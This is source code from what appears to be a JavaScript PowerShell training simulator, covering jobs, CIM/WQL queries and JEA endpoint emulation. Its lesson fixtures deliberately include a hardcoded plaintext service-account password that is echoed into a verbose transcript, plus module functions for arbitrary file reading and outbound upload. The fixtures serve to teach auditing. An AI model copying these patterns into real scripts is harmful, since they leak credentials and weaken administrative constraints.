    var job = { __type: 'PSRemotingJob', Id: (session._jobId = (session._jobId || 0) + 2) - 1, Name: name || 'Job' + session._jobId / 2, PSJobTypeName: 'BackgroundJob', State: 'Running', HasMoreData: true, Location: 'localhost', Command: (sb && sb.__src && sb.body) ? '(script block)' : '' };
    var saved = session.out; session.out = []; session._inJob = true;
    try {
      var body = sb.body || [], params = [], lead = 0;
      if (body[0] && body[0].t === 'param') { params = body[0].params; lead = 1; }
      var args = toArr(argList).map(function (v) { return { name: null, value: { t: 'lit', v: v } }; });
      job.__out = toArr(session.invokeFunction({ t: 'funcdef', name: 'Job', attrs: [], params: params, body: body.slice(lead), blocks: null }, { name: 'Job', args: args }, null));
      job.__errs = session.out.filter(function (l) { return l.cls === 'err'; }).map(function (l) { return l.text; });
      job.State = 'Completed';
    } catch (ex) { job.__out = []; job.__errs = [ex.message]; job.State = 'Failed'; }
    finally { session.out = saved; session._inJob = false; }
    session.jobs().push(job);
    return job;
  }
  DEFAULT_PROPS.PSRemotingJob = ['Id', 'Name', 'PSJobTypeName', 'State', 'HasMoreData', 'Location', 'Command'];
  def('Start-Job', 'Runs a script block in the background as a job. Get the results later with Receive-Job.', function (b) {
    var sb = b.get('ScriptBlock', 0);
    if (!sb || sb.__type !== 'ScriptBlock') throw new PSError('Start-Job needs -ScriptBlock { ... }.');
    return x3RunJob(this, sb, b.get('ArgumentList'), b.has('Name') ? toStr(b.get('Name')) : null);
  });
  function x3Jobs(session, b, input) {
    var list = session.jobs();
    if (input && input.length) return input.filter(function (j) { return j && j.__type === 'PSRemotingJob'; });
    if (b.has('Id')) { var ids = toArr(b.get('Id')).map(Number); return list.filter(function (j) { return ids.indexOf(j.Id) >= 0; }); }
    var n = b.get('Name', 0); if (n !== undefined && toArr(n).every(function (x) { return x && x.__type === 'PSRemotingJob'; })) return toArr(n);
    if (n !== undefined) { var rs = toArr(n).map(wildToRe); return list.filter(function (j) { return rs.some(function (r) { return r.test(j.Name); }); }); }
    var jb = b.get('Job'); if (jb !== undefined) return toArr(jb);
    return list;
  }
  def('Get-Job', 'Lists your background jobs and their state.', function (b, input) { return x3Jobs(this, b, input); });
  def('Wait-Job', 'Waits until jobs finish, then passes them on.', function (b, input) { return x3Jobs(this, b, input); });
  def('Receive-Job', 'Gets the output of background jobs. Add -Keep to be able to read it again.', function (b, input) {
    var self = this, out = [];
    x3Jobs(this, b, input).forEach(function (j) {
      if (!j.HasMoreData) return;
      out = out.concat(j.__out || []);
      (j.__errs || []).forEach(function (e) { self.nonTerm(e, ctxFor(b)); });
      if (!b.sw('Keep')) j.HasMoreData = false;
    });
    if (b.sw('AutoRemoveJob')) { var gone = x3Jobs(this, b, input); this._jobs = this.jobs().filter(function (j) { return gone.indexOf(j) < 0; }); }
    return out;
  });
  def('Remove-Job', 'Removes finished background jobs from the list.', function (b, input) { var gone = x3Jobs(this, b, input); this._jobs = this.jobs().filter(function (j) { return gone.indexOf(j) < 0; }); return []; });

  // ---- CIM sessions, more classes, WQL and methods ----
  Session.prototype.cimSessions = function () { return this._cims || (this._cims = []); };
  DEFAULT_PROPS.CimSession = ['Id', 'Name', 'InstanceId', 'ComputerName', 'Protocol'];
  def('New-CimSession', 'Opens a reusable management connection to one or more computers (WSMan, or DCOM for old machines).', function (b) {
    var self = this, proto = b.has('SessionOption') ? 'DCOM' : 'WSMAN', out = [];
    toArr(b.get('ComputerName', 0) || COMPUTER).forEach(function (n) {
      var nm = toStr(n);
      if (!labHost(nm)) { self.nonTerm('New-CimSession : WinRM cannot complete the operation. Verify that the specified computer name is valid, that the computer is accessible over the network, and that a firewall exception for the WinRM service is enabled. (' + nm + ')', ctxFor(b)); return; }
      var id = self.cimSessions().length + 1;
      var s = { __type: 'CimSession', Id: id, Name: 'CimSession' + id, InstanceId: x3Guid(id + 40), ComputerName: nm.toUpperCase(), Protocol: proto };
      self.cimSessions().push(s); out.push(s);
    });
    return out;
  });
  def('New-CimSessionOption', 'Settings for a CIM session, such as -Protocol Dcom for computers without WinRM.', function (b) { return { __type: 'CimSessionOptions', Protocol: toStr(b.get('Protocol') || 'Wsman') }; });
  def('Get-CimSession', 'Lists your open CIM sessions.', function (b) { var n = b.get('ComputerName'); var l = this.cimSessions(); if (n !== undefined) { var rs = toArr(n).map(wildToRe); l = l.filter(function (s) { return rs.some(function (r) { return r.test(s.ComputerName); }); }); } return l; });
  def('Remove-CimSession', 'Closes CIM sessions.', function (b, input) { var gone = input && input.length ? input : toArr(b.get('CimSession', 0) || []); this._cims = this.cimSessions().filter(function (s) { return gone.indexOf(s) < 0; }); return []; });
  var X3_CLASSES = ['Win32_OperatingSystem', 'Win32_ComputerSystem', 'Win32_BIOS', 'Win32_LogicalDisk', 'Win32_DiskDrive', 'Win32_Volume', 'Win32_Service', 'Win32_Process', 'Win32_Processor', 'Win32_PhysicalMemory', 'Win32_NetworkAdapterConfiguration', 'Win32_QuickFixEngineering', 'Win32_Share'];
  def('Get-CimClass', 'Finds CIM classes by name, with their properties and methods.', function (b) {
    var n = b.get('ClassName', 0), re = n === undefined ? /^win32_/i : wildToRe(n);
    return X3_CLASSES.filter(function (c) { return re.test(c); }).map(function (c) { return { __type: 'CimClass', CimClassName: c, CimClassMethods: (X3_METHODS[c] || []).map(function (m) { return { __type: 'CimMethod', Name: m[0], ReturnType: 'UInt32', Parameters: m[1], toString: function () { return m[0]; } }; }), CimClassProperties: '{Caption, Description, Name...}' }; });
  });
  var X3_STARTNAME = { labagent: 'LAB\\svc-deploy', labreport: 'LAB\\svc-report', mssqlserver: 'NT Service\\MSSQLSERVER', sqlserveragent: 'NT Service\\SQLSERVERAGENT', winrm: 'NT AUTHORITY\\NetworkService', dnscache: 'NT AUTHORITY\\NetworkService', w32time: 'NT AUTHORITY\\LocalService', spooler: 'LocalSystem' };
  var X3_METHODS = {
    Win32_Service: [['StartService', '{}'], ['StopService', '{}'], ['PauseService', '{}'], ['ResumeService', '{}'], ['ChangeStartMode', '{StartMode}'], ['Change', '{DisplayName, PathName, ServiceType...}'], ['Delete', '{}']],
    Win32_Process: [['Create', '{CommandLine, CurrentDirectory, ProcessStartupInformation}'], ['Terminate', '{Reason}'], ['GetOwner', '{}']],
    Win32_OperatingSystem: [['Reboot', '{}'], ['Shutdown', '{}'], ['Win32Shutdown', '{Flags, Reserved}']]
  };
  DEFAULT_PROPS.CimClass = ['CimClassName', 'CimClassMethods', 'CimClassProperties'];
  DEFAULT_PROPS.CimMethod = ['Name', 'ReturnType', 'Parameters'];
  function x3Svc(session, h) {
    var fake = { get: function () { return undefined; }, has: function () { return false; }, sw: function () { return false; }, pos: [], raw: [], named: {} };
    return toArr(withHost(session, h, function () { return COMMANDS['get-service'].impl.call(session, fake, null, {}); }));
  }
  function x3Where(objs, cond) {
    if (!cond) return objs;
    var parts = cond.split(/\s+and\s+/i);
    return objs.filter(function (o) {
      return parts.every(function (p) {
        var m = /^\s*(\w+)\s*(=|<>|!=|>=|<=|>|<|like)\s*'?([^']*?)'?\s*$/i.exec(p); if (!m) return true;
        var v = o[Object.keys(o).filter(function (k) { return k.toLowerCase() === m[1].toLowerCase(); })[0]], w = m[3];
        var vs = toStr(v).toLowerCase(), ws = w.toLowerCase(), num = !isNaN(Number(w)) && w !== '';
        switch (m[2].toLowerCase()) {
          case '=': return num ? Number(v) === Number(w) : vs === ws;
          case '<>': case '!=': return num ? Number(v) !== Number(w) : vs !== ws;
          case '>': return Number(v) > Number(w); case '<': return Number(v) < Number(w);
          case '>=': return Number(v) >= Number(w); case '<=': return Number(v) <= Number(w);
          case 'like': return new RegExp('^' + ws.replace(/[.+^${}()|\\]/g, '\\$&').replace(/%/g, '.*').replace(/_/g, '.') + '$', 'i').test(vs);
        }
        return true;
      });
    });
  }
  var _cimX3 = COMMANDS['get-ciminstance'].impl;
  COMMANDS['get-ciminstance'].impl = function (b, input, ctx) {
    var self = this, query = b.has('Query') ? toStr(b.get('Query')) : null, cls = toStr(b.get('ClassName', 0) || b.get('Class') || ''), filter = b.has('Filter') ? toStr(b.get('Filter')) : null;
    if (query) {
      var qm = /^\s*select\s+(.+?)\s+from\s+(\w+)(?:\s+where\s+(.+))?\s*$/i.exec(query);
      if (!qm) throw new PSError('Get-CimInstance : Invalid query. Use WQL like: SELECT Name, State FROM Win32_Service WHERE State = \'Stopped\'');
      cls = qm[2]; filter = qm[3] || null;
    }
    var hosts = null;
    if (b.has('CimSession')) hosts = toArr(b.get('CimSession')).map(function (s) { return s && s.__type === 'CimSession' ? s.ComputerName : toStr(s); });
    var lc = cls.toLowerCase();
    var custom = ['win32_service', 'win32_processor', 'win32_physicalmemory', 'win32_quickfixengineering'].indexOf(lc) >= 0;
    if (!hosts && !custom && !query) return _cimX3.call(this, b, input, ctx);
    var one = function (h) {
      if (lc === 'win32_service') return x3Svc(self, h).map(function (s) { return { __type: 'CimService', Name: s.Name, DisplayName: s.DisplayName, State: toStr(s.Status), StartMode: { Automatic: 'Auto', Manual: 'Manual', Disabled: 'Disabled' }[toStr(s.StartType)] || toStr(s.StartType), ProcessId: toStr(s.Status) === 'Running' ? 1000 + s.Name.length * 37 : 0, StartName: X3_STARTNAME[s.Name.toLowerCase()] || 'LocalSystem', SystemName: h, PSComputerName: hosts ? h : undefined }; });
      if (lc === 'win32_processor') return [{ __type: 'PSCustomObject', DeviceID: 'CPU0', Name: 'Intel(R) Xeon(R) Gold 6338 CPU @ 2.00GHz', NumberOfCores: h === 'LAB-SQL01' ? 8 : 4, NumberOfLogicalProcessors: h === 'LAB-SQL01' ? 8 : 4, LoadPercentage: h === 'LAB-WEB02' ? 7 : 12, SystemName: h }];
      if (lc === 'win32_physicalmemory') return [{ __type: 'PSCustomObject', BankLabel: 'None', Capacity: h === 'LAB-SQL01' ? 34359738368 : 8589934592, DeviceLocator: 'M0001', Manufacturer: 'Microsoft Corporation', PSComputerName: h }];
      if (lc === 'win32_quickfixengineering') return [['KB5048654', 12], ['KB5044281', 40], ['KB5043050', 70]].map(function (k) { return { __type: 'PSCustomObject', HotFixID: k[0], Description: 'Security Update', InstalledOn: daysAgo(k[1]), CSName: h }; });
      var bb = Object.create(b); bb.get = function (n, p) { if (/^classname$/i.test(n) || p === 0) return cls; if (/^filter$/i.test(n)) return filter || undefined; if (/^(cimsession|query|computername)$/i.test(n)) return undefined; return b.get(n, p); };
      bb.has = function (n) { if (/^(cimsession|query|computername)$/i.test(n)) return false; if (/^filter$/i.test(n)) return !!filter; return b.has(n); };
      return toArr(withHost(self, h, function () { return COMMANDS['get-ciminstance'].impl.call(self, bb, input, ctx); }));
    };
    var targets = hosts || (b.has('ComputerName') ? toArr(b.get('ComputerName')).map(toStr) : [curHost(this)]), out = [];
    targets.forEach(function (h) { var nm = toStr(h).split('.')[0].toUpperCase(); if (!labHost(nm)) { self.nonTerm('Get-CimInstance : WinRM cannot complete the operation. (' + h + ' could not be reached.)', ctxFor(b)); return; } out = out.concat(withHost(self, nm, function () { return one(nm); }).map(function (o) { if (hosts && o && typeof o === 'object' && o.PSComputerName === undefined) o.PSComputerName = nm; return o; })); });
    if (filter && custom) out = x3Where(out, filter.replace(/"/g, "'"));
    if (query) { var props = /^\s*select\s+(.+?)\s+from/i.exec(query)[1]; if (props.trim() !== '*') { var pl = props.split(',').map(function (p) { return p.trim(); }); out = out.map(function (o) { var r = { __type: 'PSCustomObject' }; pl.forEach(function (p) { var k = Object.keys(o).filter(function (kk) { return kk.toLowerCase() === p.toLowerCase(); })[0]; r[k || p] = k ? o[k] : null; }); if (o.PSComputerName) r.PSComputerName = o.PSComputerName; return r; }); } }
    return out;
  };
  DEFAULT_PROPS.CimService = ['Name', 'State', 'StartMode', 'SystemName'];
  def('Invoke-CimMethod', 'Runs a method of a CIM class or object, such as StopService on a Win32_Service instance.', function (b, input) {
    var self = this, m = toStr(b.get('MethodName', 1) || ''), objs = input && input.length ? input : toArr(b.get('InputObject') || []);
    if (!m) throw new PSError('Invoke-CimMethod needs -MethodName, like: -MethodName StopService');
    if (!objs.length) { if (/^win32_process$/i.test(toStr(b.get('ClassName', 0))) && /^create$/i.test(m)) return { __type: 'PSCustomObject', ProcessId: 4812, ReturnValue: 0, PSComputerName: curHost(this) }; throw new PSError('Invoke-CimMethod : pipe a CIM instance in, or use -InputObject, for -MethodName ' + m + '.'); }
    return objs.map(function (o) {
      if (o && o.__type === 'CimService' && /^(startservice|stopservice)$/i.test(m)) {
        var verb = /^start/i.test(m) ? 'start-service' : 'stop-service';
        var fb = { get: function (n, p) { return /^name$/i.test(n) || p === 0 ? o.Name : undefined; }, has: function (n) { return /^name$/i.test(n); }, sw: function () { return false; }, pos: [], raw: [], named: {} };
        try { withHost(self, o.SystemName, function () { COMMANDS[verb].impl.call(self, fb, null, {}); }); return { __type: 'PSCustomObject', ReturnValue: 0, PSComputerName: o.SystemName }; }
        catch (e) { return { __type: 'PSCustomObject', ReturnValue: 2, PSComputerName: o.SystemName }; }
      }
      return { __type: 'PSCustomObject', ReturnValue: 0, PSComputerName: o && o.SystemName };
    });
  });


  var _evalExprX3 = Session.prototype.evalExpr;
  Session.prototype.evalExpr = function (e) {
    if (e && e.t === 'scall' && this.langMode() === 'ConstrainedLanguage') {
      var tn = String(e.type).toLowerCase().replace(/\s+/g, '').replace(/^system\./, '');
      if (X3_CLM_OK.indexOf(tn) < 0 && !/^collections\.generic\./.test(tn)) throw new PSError('Cannot invoke method. Method invocation is supported only on core types in this language mode.');
    }
    if (e && e.t === 'index') {
      var o = _evalExprX3.call(this, e.o);
      if (o && o.__type === 'GroupCollection') {
        var k = this.evalExpr(e.i), g = typeof k === 'number' ? o.__groups.filter(function (x) { return x.Name === String(k); })[0] : o.__groups.filter(function (x) { return x.Name.toLowerCase() === toStr(k).toLowerCase(); })[0];
        return g || null;
      }
    }
    return _evalExprX3.call(this, e);
  };


  var _castX3 = Session.prototype.cast;
  Session.prototype.cast = function (type, v) {
    if (/^(system\.)?void$/i.test(String(type))) return [];
    return _castX3.call(this, type, v);
  };


  // ---- Just Enough Administration ----
  function x3Psd(v, ind) {
    ind = ind || '';
    if (v && v.__hash) return '@{ ' + Object.keys(v.__data).map(function (k) { var kk = v.__keys[k]; return (/^[A-Za-z_]\w*$/.test(kk) ? kk : "'" + kk.replace(/'/g, "''") + "'") + ' = ' + x3Psd(v.__data[k], ind); }).join('; ') + ' }';
    if (isArr(v)) return v.map(function (x) { return x3Psd(x, ind); }).join(', ');
    if (typeof v === 'boolean') return v ? '$true' : '$false';
    if (typeof v === 'number') return String(v);
    return "'" + toStr(v).replace(/'/g, "''") + "'";
  }
  def('New-PSRoleCapabilityFile', 'Creates a JEA role capability file (.psrc): which commands a role may run, and with which parameter values.', function (b) {
    var p = toStr(b.get('Path', 0)); if (!p) throw new PSError('New-PSRoleCapabilityFile needs -Path, ending in .psrc.');
    if (!/\.psrc$/i.test(p)) throw new PSError("New-PSRoleCapabilityFile : The path '" + p + "' must end in .psrc.");
    var lines = ['@{', '', "GUID = '" + x3Guid(p.length + 91) + "'", "Author = '" + (b.has('Author') ? toStr(b.get('Author')) : 'Test') + "'", "Description = '" + (b.has('Description') ? toStr(b.get('Description')).replace(/'/g, "''") : '') + "'", ''];
    ['VisibleCmdlets', 'VisibleFunctions', 'VisibleExternalCommands', 'ModulesToImport'].forEach(function (k) {
      if (!b.has(k)) { lines.push('# ' + k + ' = '); return; }
      var items = toArr(b.get(k));
      lines.push(k + ' = ' + items.map(function (x) { return x3Psd(x); }).join(',\r\n    '));
    });
    lines.push('', '}');
    this.writeFile(p, lines.join('\r\n') + '\r\n');
    return [];
  });
  def('New-PSSessionConfigurationFile', 'Creates a JEA session configuration file (.pssc): who connects, which roles they get, and as which account it runs.', function (b) {
    var p = toStr(b.get('Path', 0)); if (!p) throw new PSError('New-PSSessionConfigurationFile needs -Path, ending in .pssc.');
    var lines = ['@{', '', 'SchemaVersion = \'2.0.0.0\'', "GUID = '" + x3Guid(p.length + 17) + "'", "SessionType = '" + (b.has('SessionType') ? toStr(b.get('SessionType')) : 'Default') + "'"];
    if (b.sw('RunAsVirtualAccount')) lines.push('RunAsVirtualAccount = $true');
    if (b.has('TranscriptDirectory')) lines.push("TranscriptDirectory = '" + toStr(b.get('TranscriptDirectory')) + "'");
    if (b.has('RoleDefinitions')) lines.push('RoleDefinitions = ' + x3Psd(b.get('RoleDefinitions')));
    lines.push('', '}');
    this.writeFile(p, lines.join('\r\n') + '\r\n');
    return [];
  });
  def('Test-PSSessionConfigurationFile', 'Checks that a session configuration file (.pssc) is valid.', function (b) {
    var n = this.node(toStr(b.get('Path', 0)));
    if (!n) throw new PSError("Test-PSSessionConfigurationFile : Cannot find path '" + toStr(b.get('Path', 0)) + "' because it does not exist.");
    if (!/SessionType\s*=/.test(n.content)) { this.emitText('WARNING: The file does not have a SessionType.', 'warn'); return false; }
    return true;
  });
  Session.prototype.jeaConfigs = function () { return this._jeaConf || (this._jeaConf = {}); };
  function x3FindPsrc(session, role) {
    var hit = null;
    Object.keys(session.fs).forEach(function (k) { var n = session.fs[k]; if (n.type === 'file' && /\\roleCapabilities\\[^\\]+\.psrc$/i.test(n.path) && /\\modules\\/i.test(n.path) && session.leafOf(n.path).toLowerCase() === role.toLowerCase() + '.psrc' && n.path.indexOf('\\\\') !== 0) hit = n; });
    return hit;
  }
  function x3ParsePsrc(text) {
    var out = { cmds: {}, external: [] }, sect = function (k) { var m = new RegExp('^' + k + '\\s*=\\s*([\\s\\S]*?)(?=^\\S|\\n\\}\\s*$)', 'mi').exec(text); return m ? m[1] : ''; };
    ['VisibleCmdlets', 'VisibleFunctions'].forEach(function (k) {
      var s = sect(k), re = /@\{((?:[^{}]|@\{[^{}]*\})*)\}/g, hm;
      while ((hm = re.exec(s))) {
        var inner = /@\{([^{}]*)\}/.exec(hm[1]), outer = hm[1].replace(/@\{[^{}]*\}/, '');
        var nm = /Name\s*=\s*'([^']+)'/i.exec(outer); if (!nm) continue;
        var pn = inner ? /Name\s*=\s*'([^']+)'/i.exec(inner[1]) : null, vs = inner ? /ValidateSet\s*=\s*((?:'[^']*'\s*,?\s*)+)/i.exec(inner[1]) : null;
        out.cmds[nm[1].toLowerCase()] = { name: nm[1], param: pn ? pn[1] : null, set: vs ? vs[1].match(/'([^']*)'/g).map(function (x) { return x.slice(1, -1); }) : null };
      }
      s.replace(re, '').replace(/'([A-Za-z]+-[A-Za-z0-9*]+)'/g, function (_, n) { if (!out.cmds[n.toLowerCase()]) out.cmds[n.toLowerCase()] = { name: n, param: null, set: null }; return _; });
    });
    sect('VisibleExternalCommands').replace(/'([^']+)'/g, function (_, n) { out.external.push(n); return _; });
    return out;
  }
  def('Register-PSSessionConfiguration', 'Registers a session configuration (a JEA endpoint) so people can connect to it by name.', function (b) {
    var name = toStr(b.get('Name', 0)), p = toStr(b.get('Path') || ''), self = this;
    if (!name || !p) throw new PSError('Register-PSSessionConfiguration needs -Name and -Path (the .pssc file).');
    var n = this.node(p); if (!n) throw new PSError("Register-PSSessionConfiguration : Cannot find path '" + p + "' because it does not exist.");
    if (this.jeaConfigs()[name.toLowerCase()] && !b.sw('Force')) throw new PSError("Register-PSSessionConfiguration : Cannot register the endpoint '" + name + "': it already exists. Use Unregister-PSSessionConfiguration first, or -Force.");
    var roles = [], rm = /RoleDefinitions\s*=\s*(@\{[\s\S]*\})\s*$/m.exec(n.content), cmds = {}, external = [];
    if (rm) { var gre = /'([^']+)'\s*=\s*@\{\s*RoleCapabilities\s*=\s*((?:'[^']*'\s*,?\s*)+)\}/gi, g; while ((g = gre.exec(rm[1]))) roles.push({ group: g[1], caps: g[2].match(/'([^']*)'/g).map(function (x) { return x.slice(1, -1); }) }); }
    if (!roles.length) throw new PSError('Register-PSSessionConfiguration : The session configuration file has no RoleDefinitions, so nobody would be allowed to connect.');
    roles.forEach(function (r) { r.caps.forEach(function (c) {
      var f = x3FindPsrc(self, c);
      if (!f) throw new PSError("Register-PSSessionConfiguration : The role capability '" + c + "' wasn't found. Put " + c + ".psrc in a RoleCapabilities folder inside a module folder, like C:\\Program Files\\WindowsPowerShell\\Modules\\LabTools\\RoleCapabilities\\" + c + '.psrc');
      var parsed = x3ParsePsrc(f.content); Object.keys(parsed.cmds).forEach(function (k) { cmds[k] = parsed.cmds[k]; }); external = external.concat(parsed.external);
    }); });
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Register-PSSessionConfiguration" on target "Name: ' + name + '".'); return []; }
    this.jeaConfigs()[name.toLowerCase()] = { name: name, roles: roles, cmds: cmds, external: external, virtual: /RunAsVirtualAccount\s*=\s*\$true/i.test(n.content), host: curHost(this) };
    this.emitText('WARNING: Register-PSSessionConfiguration may need to restart the WinRM service if a configuration using this name has recently been unregistered, certain system data structures may still be cached. In that case, a restart of WinRM may be required.', 'warn');
    return [];
  });
  def('Unregister-PSSessionConfiguration', 'Removes a registered session configuration (endpoint).', function (b) {
    var name = toStr(b.get('Name', 0)); if (!this.jeaConfigs()[name.toLowerCase()]) throw new PSError("Unregister-PSSessionConfiguration : No session configuration matches criteria \"" + name + '".');
    delete this.jeaConfigs()[name.toLowerCase()]; return [];
  });
  DEFAULT_PROPS.PSSessionConfig = ['Name', 'PSVersion', 'StartupScript', 'RunAsUser', 'Permission'];
  def('Get-PSSessionConfiguration', 'Lists the session configurations (endpoints) on this computer.', function (b) {
    var base = [['microsoft.powershell', 'NT AUTHORITY\\INTERACTIVE AccessAllowed, BUILTIN\\Administrators AccessAllowed, BUILTIN\\Remote Management Users AccessAllowed'], ['microsoft.powershell.workflow', 'BUILTIN\\Administrators AccessAllowed, BUILTIN\\Remote Management Users AccessAllowed'], ['microsoft.powershell32', 'NT AUTHORITY\\INTERACTIVE AccessAllowed, BUILTIN\\Administrators AccessAllowed, BUILTIN\\Remote Management Users AccessAllowed'], ['microsoft.windows.servermanagerworkflows', 'NT AUTHORITY\\INTERACTIVE AccessAllowed, BUILTIN\\Administrators AccessAllowed']];
    var self = this, out = base.map(function (x) { return { __type: 'PSSessionConfig', Name: x[0], PSVersion: '5.1', StartupScript: '', RunAsUser: '', Permission: x[1] }; });
    Object.keys(this.jeaConfigs()).forEach(function (k) { var c = self.jeaConfigs()[k]; out.push({ __type: 'PSSessionConfig', Name: c.name, PSVersion: '5.1', StartupScript: '', RunAsUser: c.virtual ? '(virtual account)' : '', Permission: c.roles.map(function (r) { return r.group + ' AccessAllowed'; }).join(', ') }); });
    var n = b.get('Name', 0); if (n !== undefined) { var re = wildToRe(n); out = out.filter(function (o) { return re.test(o.Name); }); }
    return out;
  });
  var X3_JEA_DEFAULT = ['clear-host', 'exit-pssession', 'get-command', 'get-formatdata', 'get-help', 'measure-object', 'out-default', 'select-object'];
  var _invokeX3 = COMMANDS['invoke-command'].impl;
  COMMANDS['invoke-command'].impl = function (b, input, ctx) {
    if (!b.has('ConfigurationName')) return _invokeX3.call(this, b, input, ctx);
    var cn = toStr(b.get('ConfigurationName')), conf = this.jeaConfigs()[cn.toLowerCase()];
    if (/^microsoft\.powershell$/i.test(cn)) { var b0 = Object.create(b); b0.has = function (n) { return /^configurationname$/i.test(n) ? false : b.has(n); }; return _invokeX3.call(this, b0, input, ctx); }
    var target = b.has('ComputerName') ? toStr(toArr(b.get('ComputerName'))[0]).split('.')[0].toUpperCase() : COMPUTER;
    if (target === 'LOCALHOST' || target === '.') target = COMPUTER;
    if (!conf || conf.host !== target) throw new PSError('Invoke-Command : [' + target.toLowerCase() + '] Connecting to remote server ' + target.toLowerCase() + ' failed with the following error message : The WS-Management service cannot process the request. Cannot find the ' + cn + ' session configuration in the WSMan: drive on the ' + target + ' computer.');
    var member = conf.roles.some(function (r) { return /lab admins|web operators/i.test(r.group); });
    if (!member) throw new PSError('Invoke-Command : [' + target.toLowerCase() + '] Connecting to remote server failed: Access is denied. (Your account isn\'t in any group in RoleDefinitions.)');
    var b2 = Object.create(b); b2.has = function (n) { return /^configurationname$/i.test(n) ? false : b.has(n); };
    var saved = this._jea, keepFns = this.functions || (this.functions = {}), mod = this.node('C:\\Program Files\\WindowsPowerShell\\Modules\\LabTools\\LabTools.psm1');
    this.functions = Object.create(keepFns);
    try { if (mod) this.runSub(mod.content); this._jea = conf; return _invokeX3.call(this, b2, input, ctx); } finally { this._jea = saved; this.functions = keepFns; }
  };
  var _runCmdJea = Session.prototype.runCommand;
  Session.prototype.runCommand = function (el, input, isFirst) {
    var conf = this._jea;
    if (conf && el && el.name && !el.callee) {
      var ln = toStr(el.name).toLowerCase(), c = conf.cmds[ln];
      var visible = !!c || X3_JEA_DEFAULT.indexOf(ln) >= 0 || conf.external.some(function (x) { return x.toLowerCase().replace(/\.exe$/, '') === ln.replace(/\.exe$/, ''); });
      if (!visible) throw new PSError("The term '" + el.name + "' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.");
      if (ln === 'get-command') {
        var list = Object.keys(conf.cmds).map(function (k) { return conf.cmds[k].name; }).concat(['Clear-Host', 'Exit-PSSession', 'Get-Command', 'Get-FormatData', 'Get-Help', 'Measure-Object', 'Out-Default', 'Select-Object']).sort();
        return list.map(function (n) { return { __type: 'CommandInfo', CommandType: /^(clear-host|exit-pssession|get-command|get-formatdata|get-help|measure-object|out-default|select-object)$/i.test(n) ? 'Function' : (COMMANDS[n.toLowerCase()] ? 'Cmdlet' : 'Function'), Name: n, Version: '', Source: '', __verb: n.split('-')[0], __noun: n.split('-')[1] || '' }; });
      }
      if (c && c.param && c.set) {
        var self = this, val = null;
        el.args.forEach(function (a, i) { if ((a.name && a.name.toLowerCase() === c.param.toLowerCase()) || (!a.name && val === null && i === 0)) val = self.evalExpr(a.value); });
        toArr(val).forEach(function (v) {
          if (c.set.map(function (s) { return s.toLowerCase(); }).indexOf(toStr(v).toLowerCase()) < 0) throw new PSError('Cannot validate argument on parameter \'' + c.param + '\'. The argument "' + toStr(v) + '" does not belong to the set "' + c.set.join(',') + '" specified by the ValidateSet attribute. Supply an argument that is in the set and then try the command again.');
        });
      }
    }
    if (conf && c && this.functions && this.functions[toStr(el.name).toLowerCase()]) {
      this._jea = null;
      try { return _runCmdJea.call(this, el, input, isFirst); } finally { this._jea = conf; }
    }
    return _runCmdJea.call(this, el, input, isFirst);
  };

  // ---- files for the Expert lessons ----
  var _makeFsX3 = makeFs;
  makeFs = function () {
    var fs = _makeFsX3();
    var dir = function (p) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(20, 9), ctime: daysAgo(300, 9) }; };
    var file = function (p, c, age) { var d = daysAgo(age === undefined ? 3 : age, 10); fs[p.toLowerCase()] = { type: 'file', path: p, content: c, mtime: d, ctime: d }; };
    ['C:\\Program Files\\WindowsPowerShell', 'C:\\Program Files\\WindowsPowerShell\\Modules', 'C:\\Program Files\\WindowsPowerShell\\Modules\\LabTools', 'C:\\Program Files\\WindowsPowerShell\\Modules\\LabTools\\RoleCapabilities',
      'C:\\Lab\\Transcripts', 'C:\\Lab\\JEA', 'C:\\Lab\\WebLogs\\iis', 'D:\\Reports'].forEach(dir);
    file('D:\\Reports\\nightly.csv', 'Date,Orders,Failed\r\n' + isoDay(daysAgo(1)) + ',4127,3\r\n', 1);
    file('C:\\Program Files\\WindowsPowerShell\\Modules\\LabTools\\LabTools.psm1', [
      '# LabTools: small helpers for the lab web servers.',
      '',
      'function Get-LabCertStatus {',
      '    param([int]$Days = 30)',
      '    Get-ChildItem -Path Cert:\\LocalMachine\\My | ForEach-Object {',
      '        [pscustomobject]@{ Subject = $_.Subject; NotAfter = $_.NotAfter; DaysLeft = [int]($_.NotAfter - (Get-Date)).TotalDays; Soon = $_.NotAfter -lt (Get-Date).AddDays($Days) }',
      '    }',
      '}',
      '',
      'function Get-LabFileText {',
      '    param([Parameter(Mandatory)][string]$Path)',
      '    [System.IO.File]::ReadAllText($Path)',
      '}',
      '',
      'function New-LabReportName {',
      '    "report-$((Get-Date).ToString(\'yyyyMMdd\'))-$([guid]::NewGuid().ToString().Substring(0, 8)).csv"',
      '}',
      '',
      'function Send-LabAlert {',
      '    param([Parameter(Mandatory)][string]$Message)',
      '    $client = New-Object System.Net.WebClient',
      '    $client.UploadString(\'http://lab-mon01:17778/alert\', $Message)',
      '}',
      '',
      'function Restart-LabSite {',
      '    Restart-WebAppPool -Name LabAppPool',
      '    "LabAppPool restarted on $env:COMPUTERNAME"',
      '}'].join('\r\n') + '\r\n', 20);
    file('C:\\Lab\\Scripts\\Send-NightlyReport.ps1', [
      '# Sends the nightly report to the share. Runs as a scheduled task on LAB-WEB01.',
      '$server = \'LAB-SQL01\'',
      '$user = \'LAB\\svc-report\'',
      '$password = \'Not-A-Real-Passw0rd!\'',
      '$secure = ConvertTo-SecureString -String $password -AsPlainText -Force',
      '$cred = New-Object System.Management.Automation.PSCredential($user, $secure)',
      'Write-Verbose "Connecting to $server as $user with $password"',
      'Invoke-Command -ComputerName $server -Credential $cred -ScriptBlock { Get-ChildItem -Path D:\\Reports }'].join('\r\n') + '\r\n', 40);
    file('C:\\Lab\\Transcripts\\PowerShell_transcript.LAB-WEB01.' + isoDay(daysAgo(6)).replace(/-/g, '') + '.txt', [
      '**********************', 'Windows PowerShell transcript start', 'Username: LAB\\svc-report', 'Machine: LAB-WEB01 (Microsoft Windows NT 10.0.20348.0)', '**********************',
      'PS C:\\Lab\\Scripts> .\\Send-NightlyReport.ps1 -Verbose', 'VERBOSE: Connecting to LAB-SQL01 as LAB\\svc-report with Not-A-Real-Passw0rd!', '', '    Directory: D:\\Reports', '', 'Mode                 LastWriteTime         Length Name',
